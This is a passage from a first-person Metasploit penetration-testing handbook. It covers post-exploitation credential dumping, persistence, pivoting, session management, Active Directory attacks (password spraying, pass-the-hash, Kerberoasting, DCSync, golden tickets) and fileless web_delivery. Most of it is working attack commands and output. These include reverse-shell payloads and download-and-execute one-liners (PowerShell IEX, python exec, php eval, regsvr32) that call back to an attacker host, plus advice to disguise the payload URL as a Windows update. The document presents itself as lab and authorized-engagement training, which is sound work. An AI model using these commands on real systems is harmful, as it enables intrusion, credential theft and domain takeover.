msf6 post(windows/gather/credentials/gpp) > run
# GPP passwords are AES-encrypted with a PUBLIC key Microsoft
# published. The module decrypts them automatically. A GPP
# password is often a domain admin password, and it is sitting
# in a file every domain user can read.

# Credential collector — browser, Wi-Fi, and application passwords
msf6 > use post/windows/gather/credentials/credential_collector
msf6 post(windows/gather/credentials/credential_collector) > set SESSION 1
msf6 post(windows/gather/credentials/credential_collector) > run

# Hashdump as a post module (same data as the Meterpreter command)
msf6 > use post/windows/gather/hashdump
msf6 post(windows/gather/hashdump) > set SESSION 1
msf6 post(windows/gather/hashdump) > run
```

Persistence and access modules:

```
# Enable RDP so I can come back without Metasploit
msf6 > use post/windows/manage/enable_rdp
msf6 post(windows/manage/enable_rdp) > set SESSION 1
msf6 post(windows/manage/enable_rdp) > run
# Then connect: xfreerdp /v:10.10.10.40 /u:Administrator /p:<password>
# RDP access is loud and logged. I only enable it when the
# engagement explicitly allows it, and I disable it at the end.

# Persistence — a Meterpreter that calls back on reboot
msf6 > use exploit/windows/local/persistence_service
msf6 exploit(windows/local/persistence_service) > set SESSION 1
msf6 exploit(windows/local/persistence_service) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(windows/local/persistence_service) > set LHOST 10.10.14.5
msf6 exploit(windows/local/persistence_service) > set LPORT 4444
msf6 exploit(windows/local/persistence_service) > set REXENAME updater
msf6 exploit(windows/local/persistence_service) > exploit
# This installs a Windows service that runs my payload at boot.
# Persistence on a real engagement needs explicit written approval
# — it changes the target permanently, and I must remove it at the
# end of the test. My cleanup command, run before I close out:
msf6 > use post/windows/manage/persistence_exe
# (or remove the service by hand: sc delete updater)

# Migrate the session to a safer process from a post module
msf6 > use post/windows/manage/migrate
msf6 post(windows/manage/migrate) > set SESSION 1
msf6 post(windows/manage/migrate) > set SPAWN true
msf6 post(windows/manage/migrate) > run

# Upgrade a plain shell session to Meterpreter
msf6 > use post/multi/manage/shell_to_meterpreter
msf6 post(multi/manage/shell_to_meterpreter) > set SESSION 1
msf6 post(multi/manage/shell_to_meterpreter) > set LHOST 10.10.14.5
msf6 post(multi/manage/shell_to_meterpreter) > set LPORT 4445
msf6 post(multi/manage/shell_to_meterpreter) > run
# Same as sessions -u, but as a module with more options.
```

## 22. Pivoting with autoroute, full walkthrough

Pivoting is using a compromised host to reach a network I cannot reach directly. The scenario: I own a host on 10.10.10.0/24. That host has a second interface on 192.168.56.0/24, an internal network with no route from Kali. Everything in this section happens inside the scope of the lab.

```
# Step 1 — I have a Meterpreter session on the pivot host (10.10.10.40)
meterpreter > sysinfo
meterpreter > ipconfig
# Interface 12: 10.10.10.40 — the network I came in on
# Interface 14: 192.168.56.10 — the internal network

# Step 2 — confirm the internal network exists and has live hosts
meterpreter > run post/multi/gather/ping_sweep RHOSTS=192.168.56.0/24
[*] 192.168.56.1 is alive
[*] 192.168.56.20 is alive
[*] 192.168.56.30 is alive
# Three live hosts inside. 192.168.56.20 is my next target.

# Step 3 — add a route through the session
meterpreter > run autoroute -s 192.168.56.0/24
[*] Adding a route to 192.168.56.0/255.255.255.0...
[+] Added route to 192.168.56.0/255.255.255.0 via 10.10.10.40
[*] Use the command 'route print' to list all routes.

meterpreter > run autoroute -p
Active Routing Table
====================

   Subnet             Netmask            Gateway
   ------             -------            -------
   192.168.56.0       255.255.255.0      Session 1

# The route lives in Metasploit, not in the OS. Only Metasploit
# modules can use it. Nmap cannot — that is what portfwd is for
# (section 24).

# Step 4 — background the session and scan the internal network
# THROUGH the pivot, using a Metasploit module
meterpreter > background
[*] Backgrounding session 1...

msf6 > use auxiliary/scanner/portscan/tcp
msf6 auxiliary(scanner/portscan/tcp) > set RHOSTS 192.168.56.20
msf6 auxiliary(scanner/portscan/tcp) > set PORTS 1-1000
msf6 auxiliary(scanner/portscan/tcp) > run
[*] 192.168.56.20:445 - TCP OPEN
[*] 192.168.56.20:3389 - TCP OPEN
# The scan ran through the pivot. Kali never touched 192.168.56.20
# directly — the traffic went Kali -> 10.10.10.40 -> 192.168.56.20.

# Step 5 — exploit the internal host through the pivot
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(ms17_010_eternalblue) > set RHOSTS 192.168.56.20
# CRITICAL: use a BIND payload here, not reverse. The internal host
# cannot route back to Kali — there is no route from 192.168.56.0/24
# to 10.10.14.5. A reverse payload would call back into nothing.
msf6 exploit(ms17_010_eternalblue) > set PAYLOAD windows/x64/meterpreter/bind_tcp
msf6 exploit(ms17_010_eternalblue) > set RPORT 4444
msf6 exploit(ms17_010_eternalblue) > exploit
[*] Meterpreter session 2 opened (10.10.14.5:4444 -> 192.168.56.20:4444)
# Two sessions now. Session 1 is the pivot, session 2 is the
# internal host. The chain is Kali -> pivot -> internal.
```

The same route, added as a post module instead of from the session:

```
msf6 > use post/multi/manage/autoroute
msf6 post(multi/manage/autoroute) > set SESSION 1
msf6 post(multi/manage/autoroute) > set SUBNET 192.168.56.0
msf6 post(multi/manage/autoroute) > set NETMASK 255.255.255.0
msf6 post(multi/manage/autoroute) > run

msf6 > route print
# Same result, different path. The post module version is what I
# use in resource scripts, because it does not need an interactive
# session.

# Remove a route when I am done
msf6 > route flush
meterpreter > run autoroute -d 192.168.56.0/24
```

Rules for pivoting:

```
- autoroute only works with a real Meterpreter session. A plain
  shell session cannot route — upgrade it first (sessions -u).
- The route only applies to Metasploit modules. External tools
  (Nmap, curl, Burp) cannot use it — they need portfwd or SOCKS.
- One pivot per subnet. If the internal host has a THIRD network,
  pivot again from session 2. Chains of three pivots work, but
  every hop halves the speed and doubles the failure points.
- When the pivot session dies, every route through it dies too.
  Keep the pivot session alive and migrated to a stable process.
```

## 23. SOCKS proxy and proxychains, hands-on

autoroute lets Metasploit modules reach the internal network. A SOCKS proxy lets EVERYTHING reach it — Nmap, Burp, curl, SSH, RDP. I set up the proxy when I need a tool Metasploit does not have.

```
# Step 1 — the route must already exist (section 22)
meterpreter > run autoroute -s 192.168.56.0/24
meterpreter > background

# Step 2 — start the SOCKS proxy server inside Metasploit
msf6 > use auxiliary/server/socks_proxy
msf6 auxiliary(server/socks_proxy) > set SRVPORT 9050
msf6 auxiliary(server/socks_proxy) > set SRVHOST 127.0.0.1
msf6 auxiliary(server/socks_proxy) > run -j
[*] Auxiliary module running as background job 0.

# socks_proxy is SOCKS5. The older socks4a module is SOCKS4a:
msf6 > use auxiliary/server/socks4a
msf6 auxiliary(server/socks4a) > set SRVPORT 1080
msf6 auxiliary(server/socks4a) > run -j

# Step 3 — point proxychains at the proxy
# /etc/proxychains4.conf — add or uncomment:
socks5  127.0.0.1 9050
# (or: socks4  127.0.0.1 1080 — for the socks4a module)

# Step 4 — run any tool through the pivot
proxychains nmap -sT -Pn -p 445,3389 192.168.56.20
# -sT (connect scan) is mandatory through a proxy. -sS (SYN scan)
# cannot work — a SOCKS proxy does not forward raw packets.

proxychains curl http://192.168.56.20/
proxychains ssh user@192.168.56.20
proxychains xfreerdp /v:192.168.56.20 /u:Administrator /p:Password1

# Even a whole second msfconsole through the proxy:
proxychains msfconsole -q
# Every module in that console reaches the internal network.
```

What breaks through a proxy, and why:

```
- Nmap -sS / -sU: raw packets do not travel through SOCKS.
  Use -sT and -sV only.
- Nmap OS detection (-O): needs raw packets. Does not work.
- UDP scans: SOCKS5 supports UDP associate, but most tools do
  not use it. Assume TCP only.
- Speed: every packet makes three hops. A full port scan of one
  host takes minutes, not seconds. Scan narrow port lists.
```

## 24. portfwd, hands-on: local and reverse

portfwd forwards one specific port from the target side to my side (or the reverse). It is the tool I use when I need ONE service from the internal network, not the whole subnet.

```
# Forward the internal host's port 80 to my local port 1234
meterpreter > portfwd add -l 1234 -p 80 -r 192.168.56.20
[*] Local TCP relay created: 127.0.0.1:1234 <-> 192.168.56.20:80

# Now the internal web server is on my localhost
$ curl http://127.0.0.1:1234/
$ nmap -sV -p 1234 127.0.0.1
$ firefox http://127.0.0.1:1234/
# Burp, Nmap, curl — every tool works against localhost:1234,
# and the traffic flows through the Meterpreter session to the
# internal host. No route, no SOCKS, no proxychains needed.

# Forward RDP from the internal host to my machine
meterpreter > portfwd add -l 3300 -p 3389 -r 192.168.56.20
$ xfreerdp /v:localhost:3300 /u:Administrator /p:Password1

# List and manage forwards
meterpreter > portfwd list
meterpreter > portfwd delete -l 1234
meterpreter > portfwd flush
# flush removes every forward. I run it at the end of every
# session so no relay is left behind.
```

Reverse port forward — the other direction. The target forwards a port on MY machine back to itself. I use it when the internal host needs to reach something on my network — most commonly, when I want a second-stage payload on the internal host to call back to a handler it cannot reach directly.

```
# The internal host will connect to 192.168.56.10:1234 (the pivot's
# internal address). The pivot forwards that to my handler on
# 10.10.14.5:8081.
meterpreter > portfwd add -R -l 8081 -p 1234 -L 10.10.14.5
[*] Local TCP relay created: 192.168.56.10:1234 <-> 10.10.14.5:8081

# Start the handler on 8081
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 10.10.14.5
msf6 exploit(multi/handler) > set LPORT 8081
msf6 exploit(multi/handler) > exploit -j

# Generate the payload for the internal host — LHOST is the pivot's
# INTERNAL address, LPORT is the forwarded port
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.56.10 LPORT=1234 -f exe -o internal.exe
# When internal.exe runs on 192.168.56.20, it connects to
# 192.168.56.10:1234, the pivot forwards it to my handler, and the
# session opens. The internal host never talks to Kali directly.
```

portfwd vs autoroute vs SOCKS — which one, when:

```
portfwd     One service, one port. Fastest to set up, easiest to
            explain in a report. Use it when I need exactly one
            thing (a web app, RDP, one database).
autoroute   Whole subnet, Metasploit modules only. Use it when I
            need to scan and exploit many hosts inside.
SOCKS       Whole subnet, any tool. Use it when I need Nmap, Burp
            or curl against the internal network.
```

## 25. Database and workspaces, full engagement workflow

The database is the difference between a test and a mess. Without it, hosts, credentials and loot live in my head and in scrollback. With it, everything is queryable, exportable, and reportable. This is the workflow I run on every engagement, start to finish.

```
# 1. New workspace for the engagement
msf6 > workspace -a client-acme-2026
msf6 > workspace client-acme-2026

# 2. Import existing scan data
msf6 > db_import /tmp/nmap_acme.xml
msf6 > db_import /tmp/nessus_acme.nessus
# db_import takes Nmap XML, Nessus, Burp XML, and Metasploit XML.

# 3. Or scan from inside Metasploit and store it directly
msf6 > db_nmap -sV -Pn 10.10.10.0/24
# db_nmap is Nmap with the results written straight to the database.
# Same flags as Nmap, same output, plus the database records.

# 4. Review what the database knows
msf6 > hosts
Hosts
=====

address       mac                name  os_name          os_flavor  os_sp  purpose  info
-------       ---                ----  -------          ---------  -----  -------  ----
10.10.10.40   00:0c:29:ab:cd:ef        Windows 7        Professional  SP1  server
10.10.10.20   00:0c:29:12:34:56        Windows 2012     Standard    R2     server

msf6 > hosts -c address,os_name
msf6 > hosts -S Windows
# -S searches hosts by string. -c picks the columns.

msf6 > services
msf6 > services -p 445
msf6 > services -S http
msf6 > services -u
# -u shows only services with no known vulnerability recorded.

msf6 > vulns
# Every vulnerability the framework has recorded against a host —
# from check results, from imports, from exploit successes.

# 5. Set RHOSTS from the database instead of typing IPs
msf6 > hosts -R
# -R takes every host in the database and sets RHOSTS to the list.
# One command, no typos, no missed hosts.

# 6. Credentials — everything found, in one table
msf6 > creds
Credentials
===========

host          origin          service        public         private        realm  private_type
----          ------          -------        ------         -------        -----  ------------
10.10.10.40   10.10.10.40     445/tcp (smb)  Administrator  Password1      CORP   Password
10.10.10.40   10.10.10.40     445/tcp (smb)  harry          aad3b435...    CORP   NTLM hash

msf6 > creds -S Administrator
msf6 > creds -t ntlm
# -t filters by type: password, ntlm, ssh_key, krb5tgs-rc4...

# Export one hash for an offline cracker
msf6 > creds -t krb5tgs-rc4 -O 10.10.10.40 -o /tmp/krb5tgs.hcat

# 7. Loot — files I collected, with their origin recorded
msf6 > loot
Loot
====

host         service  type              name                    content-type  info
----         -------  ----              ----                    ------------  ----
10.10.10.40  445/tcp  windows.hashes    smb_hashes.txt          text/plain
10.10.10.40  3389/tcp windows.registry  SYSTEM                  application/octet-stream

# 8. Notes — free-text records attached to a host or service
msf6 > notes -h
msf6 > notes -t "Admin password is the same on all workstations" 10.10.10.40
# I write scope notes here: what is out of scope, what I was told
# not to touch, who to call if something breaks.

# 9. Export everything for the report
msf6 > db_export -f xml /tmp/acme-metasploit.xml
msf6 > db_export -f csv /tmp/acme-metasploit.csv
# The XML export imports into other tools. The CSV opens in a
# spreadsheet for the client-facing findings table.

# 10. Back up the workspace before I close out
msf6 > db_export -f xml /tmp/acme-backup.xml
# If the database dies, the export is my only copy. I make one
# after every session, not at the end of the engagement.
```

## 26. Resource scripts and automation, hands-on

Resource scripts are text files full of msfconsole commands. Metasploit runs them in order. They turn a 40-command setup into one command, and they make my work repeatable — the same scan, the same handler, the same workspace, every time, with no typos.

```
# scan.rc — my standard recon script
workspace -a recon-2026
workspace recon-2026
setg RHOSTS 10.10.10.0/24
setg THREADS 10
db_nmap -sV -Pn 10.10.10.0/24
use auxiliary/scanner/smb/smb_version
run
use auxiliary/scanner/smb/smb_enumshares
run
use auxiliary/scanner/ssh/ssh_version
run
hosts
services

# Run it from inside msfconsole
msf6 > resource /tmp/scan.rc

# Run it at startup — Metasploit starts and immediately runs the script
$ msfconsole -q -r /tmp/scan.rc

# Run one command at startup without a script file
$ msfconsole -q -x "workspace -a quick; db_nmap -sV 10.10.10.40"

# Save the commands I just ran as a script, so I can replay them
msf6 > makerc /tmp/session-2026-12-09.rc
[*] Saving last 42 commands to /tmp/session-2026-12-09.rc
# makerc is how I turn a manual session into a repeatable script.
# I run it at the end of every engagement day.
```

A handler script — the listener I start at the beginning of every test:

```
# handler.rc
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST 10.10.14.5
set LPORT 443
set ExitOnSession false
set HandlerSSLCert /tmp/my-cert.pem
exploit -j
use exploit/multi/handler
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST 10.10.14.5
set LPORT 4444
set ExitOnSession false
exploit -j

$ msfconsole -q -r /tmp/handler.rc
# Two listeners, two payload families, one command. They sit in
# the background as jobs while I work.
```

Automation rules:

```
- A resource script must never contain a password in plain text.
  Read credentials from a file, or type them at the prompt.
- Test every script in the lab first. A script that runs an
  exploit module will exploit — there is no confirmation prompt.
- Keep scripts in version control, one per engagement type:
  recon.rc, handler.rc, pivot.rc, cleanup.rc.
- cleanup.rc is the most important one. It kills jobs, flushes
  routes, deletes port forwards, and exports the database:
  jobs -K
  route flush
  sessions -K
  db_export -f xml /tmp/final-export.xml
```

Jobs — background work inside the console:

```
msf6 > jobs
msf6 > jobs -l
msf6 > jobs -k 0
msf6 > kill 0
# exploit -j starts a module as a job. run -j starts an auxiliary
# module as a job. A handler is a job. A SOCKS proxy is a job.
# Anything I start in the background, I track with jobs -l.
```

## 27. Session management: background, upgrade, transport, timeouts

Sessions are the live connections to compromised hosts. Managing them well is the difference between a controlled engagement and a pile of dead shells.

```
# List every session
msf6 > sessions
Active sessions
===============

  Id  Name  Type                 Information                       Connection
  --  ----  ----                 -----------                       ----------
  1         meterpreter x64/windows  NT AUTHORITY\SYSTEM @ BLUE   10.10.14.5:4444 -> 10.10.10.40:49159
  2         shell x64/linux      root @ metasploitable            10.10.14.5:4444 -> 192.168.1.10:4444

# Interact with one
msf6 > sessions -i 1
meterpreter >

# Background it — Ctrl+Z, or the background command
meterpreter > background
[*] Backgrounding session 1...
msf6 >

# From msfconsole, background with Ctrl+Z at the prompt.
# It asks: Background session 1? [y/N] — answer y.

# Upgrade a plain shell to Meterpreter
msf6 > sessions -u 1
[*] Executing 'post/multi/manage/shell_to_meterpreter' on session 1
[*] Meterpreter session 3 opened
# Upgrade only works when the shell has the right privileges and
# the target can run the stager. On a restricted shell it fails —
# then I use web_delivery instead (section 30).

# Name a session so I can find it later
msf6 > sessions -n blue-dc -i 1
msf6 > sessions -l -v
# -v shows the extra detail: the exploit that opened it, the
# payload, the transport, the last check-in time.

# Kill one session, or all of them
msf6 > sessions -k 1
msf6 > sessions -K
# -K kills every session. I run it at the end of every engagement,
# after the database export. A session left open is a connection
# left open to a client's network.
```

Transports — change how a live session talks back to me:

```
meterpreter > transport list
Session Expiry    : @ 2026-12-09 14:30:00
    Current transport: reverse_tcp, 10.10.14.5:4444

meterpreter > transport add -t reverse_https -l 10.10.14.5 -p 443
[*] Adding new transport: reverse_https, 10.10.14.5:443

meterpreter > transport change -t reverse_https -l 10.10.14.5 -p 443
[*] Changing current transport to: reverse_https, 10.10.14.5:443
# The session switches from plain TCP to HTTPS mid-session, without
# dropping. I do this when the network starts inspecting traffic
# and my plain TCP session is at risk.

meterpreter > transport next
meterpreter > transport prev
# Cycle through the transports I have added.

meterpreter > transport sleep 60
# The session goes quiet for 60 seconds between check-ins.
# Less beaconing, less noise on the network.

# Communication timeouts — how long the session waits before
# deciding the handler is gone
meterpreter > set_timeouts -t 300
meterpreter > set_timeouts
# -t sets the communication timeout in seconds. A longer timeout
# keeps the session alive across network interruptions. A shorter
# one kills dead sessions fast so I am not waiting on them.
```

Session hygiene:

```
- Migrate every session in the first minute. The exploited process
  is the least stable process on the box.
- Name sessions after the host and the user (blue-dc-SYSTEM).
  "Session 1" means nothing in a report.
- Check sessions -l at the start of every work session. Dead
  sessions from yesterday are not coming back.
- Never leave a session open overnight on a client network.
  Export, kill, and re-establish in the morning.
```

## 28. AD attacks with Metasploit: psexec, smb_login, GPP, Kerberoasting, AS-REP

Active Directory is where Metasploit earns its keep. A single credential, reused across a domain, is worth more than any single exploit. This section is the AD workflow I run on every domain engagement, in order.

```
# Step 1 — spray for valid credentials (SMB login)
msf6 > use auxiliary/scanner/smb/smb_login
msf6 auxiliary(scanner/smb/smb_login) > set RHOSTS 10.10.10.0/24
msf6 auxiliary(scanner/smb/smb_login) > set SMBUser administrator
msf6 auxiliary(scanner/smb/smb_login) > set PASS_FILE /usr/share/wordlists/rockyou.txt
msf6 auxiliary(scanner/smb/smb_login) > set STOP_ON_SUCCESS true
msf6 auxiliary(scanner/smb/smb_login) > set THREADS 5
msf6 auxiliary(scanner/smb/smb_login) > run
[+] 10.10.10.40:445 - Login Successful: CORP\administrator:Password1
# THREADS 5, not 50 — a spray that locks accounts is a finding
# I created, not one I found. Slow and quiet beats fast and locked.

# With a username list and a password list together
msf6 auxiliary(scanner/smb/smb_login) > set USER_FILE /tmp/users.txt
msf6 auxiliary(scanner/smb/smb_login) > set PASS_FILE /tmp/passwords.txt
msf6 auxiliary(scanner/smb/smb_login) > set BLANK_PASSWORDS true
msf6 auxiliary(scanner/smb/smb_login) > run
# BLANK_PASSWORDS tries an empty password for every user first.
# It costs nothing and finds the accounts nobody secured.
```

```
# Step 2 — psexec with the credential (password)
msf6 > use exploit/windows/smb/psexec
msf6 exploit(windows/smb/psexec) > set RHOSTS 10.10.10.40
msf6 exploit(windows/smb/psexec) > set SMBDomain CORP
msf6 exploit(windows/smb/psexec) > set SMBUser administrator
msf6 exploit(windows/smb/psexec) > set SMBPass Password1
msf6 exploit(windows/smb/psexec) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(windows/smb/psexec) > set LHOST 10.10.14.5
msf6 exploit(windows/smb/psexec) > set LPORT 4444
msf6 exploit(windows/smb/psexec) > exploit
[*] Meterpreter session 1 opened
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
# psexec creates a service on the target that runs my payload.
# It needs local admin rights — which is why the credential from
# Step 1 matters. No admin credential, no psexec.

# Step 2b — psexec with a HASH instead of a password (pass-the-hash)
msf6 exploit(windows/smb/psexec) > set SMBUser administrator
msf6 exploit(windows/smb/psexec) > set SMBPass aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0
msf6 exploit(windows/smb/psexec) > unset SMBDomain
msf6 exploit(windows/smb/psexec) > exploit
# Format is LM:NT. The empty LM hash (aad3b435...) is standard
# on modern Windows. The NT hash is the real credential.
# I never need the plaintext password — the hash IS the password
# as far as SMB is concerned.
```

```
# Step 3 — Group Policy Preferences (passwords in SYSVOL)
msf6 > use post/windows/gather/credentials/gpp
msf6 post(windows/gather/credentials/gpp) > set SESSION 1
msf6 post(windows/gather/credentials/gpp) > run
[+] Found GPP password in \\CORP\SYSVOL\CORP\Policies\{31B2F340-...}\MACHINE\Preferences\Groups\Groups.xml
[+] Password: LocalAdmin123  Username: LocalAdmin
# GPP passwords are encrypted with a key Microsoft published.
# Anyone who can read SYSVOL can decrypt them. Every domain user
# can read SYSVOL. That is the finding.
```

```
# Step 4 — Kerberoasting (native Metasploit module)
# Finds service accounts whose passwords are weak, by requesting
# their Kerberos tickets and cracking them offline.
msf6 > use auxiliary/gather/kerberoast
msf6 auxiliary(gather/kerberoast) > set RHOSTS 10.10.10.10
msf6 auxiliary(gather/kerberoast) > set DOMAIN CORP
msf6 auxiliary(gather/kerberoast) > set USERNAME jdoe
msf6 auxiliary(gather/kerberoast) > set PASSWORD Password1
msf6 auxiliary(gather/kerberoast) > run
[*] 10.10.10.10 - Found kerberoastable account: svc_sql
[*] 10.10.10.10 - Found kerberoastable account: svc_backup
[*] 10.10.10.10 - TGS hash for svc_sql stored in the database.
# The module queries LDAP for SPNs, requests the TGS tickets, and
# stores the hashes in the database. No Impacket, no Python needed.

# Crack the harvested hash with the built-in cracker module
msf6 > use auxiliary/analyze/crack_windows
msf6 auxiliary(analyze/crack_windows) > set MODE hashcat
msf6 auxiliary(analyze/crack_windows) > set HASH_FILE /tmp/krb5tgs.hcat
msf6 auxiliary(analyze/crack_windows) > set WORDLIST /usr/share/wordlists/rockyou.txt
msf6 auxiliary(analyze/crack_windows) > run
# Or export and crack by hand:
msf6 > creds -t krb5tgs-rc4 -O 10.10.10.10 -o /tmp/krb5tgs.hcat
$ hashcat -m 13100 /tmp/krb5tgs.hcat /usr/share/wordlists/rockyou.txt
# Mode 13100 is Kerberos 5 TGS-REP, etype 23 (RC4).

# Target one service account only
msf6 auxiliary(gather/kerberoast) > set TARGET_USER svc_sql
msf6 auxiliary(gather/kerberoast) > run
```

```
# Step 5 — AS-REP roasting (accounts without Kerberos pre-auth)
msf6 > use auxiliary/gather/asrep
msf6 auxiliary(gather/asrep) > set RHOSTS 10.10.10.10
msf6 auxiliary(gather/asrep) > set DOMAIN CORP
msf6 auxiliary(gather/asrep) > set USERNAME jdoe
msf6 auxiliary(gather/asrep) > run
# An account with pre-auth disabled hands me its AS-REP hash
# without any password at all. Crack it offline with hashcat
# mode 18200.
$ hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt

# Enumerate kerberoastable accounts through LDAP first
msf6 > use auxiliary/gather/ldap_query
msf6 auxiliary(gather/ldap_query) > set RHOSTS 10.10.10.10
msf6 auxiliary(gather/ldap_query) > set USERNAME jdoe
msf6 auxiliary(gather/ldap_query) > set PASSWORD Password1
msf6 auxiliary(gather/ldap_query) > set BASE_DN DC=CORP,DC=local
msf6 auxiliary(gather/ldap_query) > set ACTION ENUM_USER_SPNS_KERBEROAST
msf6 auxiliary(gather/ldap_query) > run
```

## 29. DCSync and golden ticket with Kiwi, hands-on

DCSync is the most powerful attack in this file. It asks the domain controller to replicate an account to me, the way a real domain controller would. One command returns every hash in the domain. I run it once, save the output, and stop.

```
# Prerequisites: a session on the domain controller, or a session
# with replication rights (Domain Admin, or an account with
# Replicating Directory Changes permissions).
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
meterpreter > sysinfo
# Confirm I am on the DC before I try this. DCSync from a
# workstation does nothing.

meterpreter > load kiwi

# Pull the krbtgt hash — the key to the whole domain
meterpreter > dcsync_ntlm krbtgt
[*]   Username : krbtgt
[*]   Hash NTLM: 3d5b3a1a2b3c4d5e6f7a8b9c0d1e2f3a

# Pull the Domain Administrator hash
meterpreter > dcsync_ntlm Administrator
[*]   Username : Administrator
[*]   Hash NTLM: 31d6cfe0d16ae931b73c59d7e0c089c0

# DCSync the whole domain (one user at a time — there is no
# "dump everything" flag, and that is deliberate)
meterpreter > dcsync_ntlm svc_sql
meterpreter > dcsync_ntlm svc_backup
```

Golden ticket — forge a Kerberos ticket with the krbtgt hash:

```
# Build the ticket (all values from the domain I enumerated)
meterpreter > golden_ticket_create -u Administrator -d corp.local \
  -k 3d5b3a1a2b3c4d5e6f7a8b9c0d1e2f3a \
  -s S-1-5-21-1234567890-1234567890-1234567890 \
  -t /tmp/golden.kirbi
# -u: the user the ticket claims to be
# -d: the domain
# -k: the krbtgt NT hash from DCSync
# -s: the domain SID (from whoami /user, or from ldap_query)
# -t: where to write the ticket file

# Use the ticket
meterpreter > kerberos_ticket_use /tmp/golden.kirbi
# Or pass the base64 content directly:
meterpreter > kerberos_ticket_use <base64_ticket_data>

# Verify it worked — list the tickets, then access a resource
# I had no rights to before:
meterpreter > kerberos_ticket_list
meterpreter > shell
C:\> dir \\dc01.corp.local\C$
# Access granted. The ticket is valid for 10 years by default.
```

Silver ticket — forge a ticket for ONE service, with that service account's hash:

```
meterpreter > kerberos_ticket_list
# Find the service ticket I want to forge (cifs, http, ldap...)
meterpreter > execute -f cmd.exe -i
# Inside the shell, use Kiwi's kerberos::silver, or build it with
# the ticket creation command and the service account hash from
# creds_all. The silver ticket only works against that one service,
# on that one host — narrower than a golden ticket, and harder for
# a defender to notice, because it never touches the DC.
```

Reporting note: DCSync and golden tickets are the findings I report first, in plain language, with the exact commands and output. A client who understands nothing else about the test understands "anyone with this hash can become any user in your domain for the next ten years".

## 30. Web delivery and fileless attacks, full walkthrough

exploit/multi/script/web_delivery starts a web server on my machine that serves a payload script. The target downloads the script and executes it in memory — nothing is written to disk. This is the delivery method I use when a file-based payload would be caught, and when I already have a way to run one command on the target (command injection, RDP, a shell).

```
# Step 1 — start the delivery server (PowerShell target)
msf6 > use exploit/multi/script/web_delivery
msf6 exploit(web_delivery) > show targets
   Id  Name
   --  ----
   0   Python
   1   PHP
   2   PSH
   3   Regsvr32
   4   PubPrn
   5   SyncAppvPublishingServer
   6   PSH (Binary)
msf6 exploit(web_delivery) > set TARGET 2
msf6 exploit(web_delivery) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(web_delivery) > set LHOST 10.10.14.5
msf6 exploit(web_delivery) > set LPORT 4444
msf6 exploit(web_delivery) > set URIPATH /win_update
msf6 exploit(web_delivery) > exploit
[*] Exploit running as background job.
[*] Started reverse TCP handler on 10.10.14.5:4444
[*] Using URL: http://0.0.0.0:8080/win_update
[*] Local IP: http://10.10.14.5:8080/win_update
[*] Server started.
[*] Run the following command on the target machine:
powershell.exe -nop -w hidden -c $k=new-object net.webclient;
$k.proxy=[Net.WebRequest]::GetSystemWebProxy();
$k.Proxy.Credentials=[Net.CredentialCache]::DefaultCredentials;
IEX $k.downloadstring('http://10.10.14.5:8080/win_update');

# Step 2 — run that one command on the target.
# However I got command execution (injection, RDP, a shell), I paste
# the command there. The target downloads the script into memory,
# executes it, and the session opens:
[*] 10.10.10.40 web_delivery - Delivering Payload
[*] Sending stage (200262 bytes) to 10.10.10.40
[*] Meterpreter session 1 opened (10.10.14.5:4444 -> 10.10.10.40:49159)

# URIPATH matters: /win_update looks like a Windows update check.
# The random default path looks like what it is. I always set a
# plausible URIPATH.
```

The other targets, and when I use them:

```
# Target 0 — Python. The target has Python, no PowerShell.
msf6 exploit(web_delivery) > set TARGET 0
msf6 exploit(web_delivery) > set PAYLOAD python/meterpreter/reverse_tcp
# Command on the target:
python -c "import urllib2; r = urllib2.urlopen('http://10.10.14.5:8080/win_update'); exec(r.read());"

# Target 1 — PHP. I have code execution inside a PHP application.
msf6 exploit(web_delivery) > set TARGET 1
msf6 exploit(web_delivery) > set PAYLOAD php/meterpreter/reverse_tcp
# Command on the target:
php -d allow_url_fopen=true -r "eval(file_get_contents('http://10.10.14.5:8080/win_update'));"

# Target 3 — Regsvr32 (Squiblydoo). Application whitelisting blocks
# unsigned binaries, but regsvr32.exe is a signed Microsoft binary
# that fetches a .sct file and executes the PowerShell inside it.
msf6 exploit(web_delivery) > set TARGET 3
msf6 exploit(web_delivery) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
# Command on the target:
regsvr32 /s /n /u /i:http://10.10.14.5:8080/win_update.sct scrobj.dll

# Target 4 — PubPrn. Same idea through pubprn.vbs.
msf6 exploit(web_delivery) > set TARGET 4
# Command on the target:
C:\Windows\System32\Printing_Admin_Scripts\en-US\pubprn.vbs 127.0.0.1 script:http://10.10.14.5:8080/win_update.sct

# Target 6 — PSH (Binary). Writes a file to disk, unlike the
# other PSH target. I use it only when I need a custom binary
# delivered, not when I need to stay fileless.
```

Shell upgrade — web_delivery is also how I turn a plain shell into a Meterpreter session:

```
# I have a plain shell (from ssh_login, or a web shell). I want
# Meterpreter's tools. Start web_delivery, then paste the command
# into the shell I already have:
msf6 > sessions -i 1
$ python -c "import urllib2; r = urllib2.urlopen('http://10.10.14.5:8080/win_update'); exec(r.read());"
[*] Meterpreter session 2 opened
# The shell session stays open. The Meterpreter session is the one
# I work in from here.
```

Fileless rules:

```
- Fileless means nothing on disk. It does not mean invisible.
  The PowerShell command line, the network connection, and the
  process tree are all visible to a defender who looks.
- Use HTTPS for the delivery URL when the target allows it
  (SRVHOST + SSL options on the module). Plain HTTP delivery is
  readable by any network sensor between me and the target.
- The delivery server stays up only while the job runs. Kill the
  job (jobs -k) when I am done, or the URL stays live.
```

## 31. End-to-end attack workflow: from scan to domain admin (lab walkthrough)

This is the full workflow as I run it in the lab, end to end, on one target network. The lab is the Hack The Box / TryHackMe style network: one internet-facing host, one internal subnet, one domain controller. Every step below uses a technique from an earlier section. Nothing here is new — the value is in the order.

```
PHASE 1 — RECON (30 minutes)
------------------------------
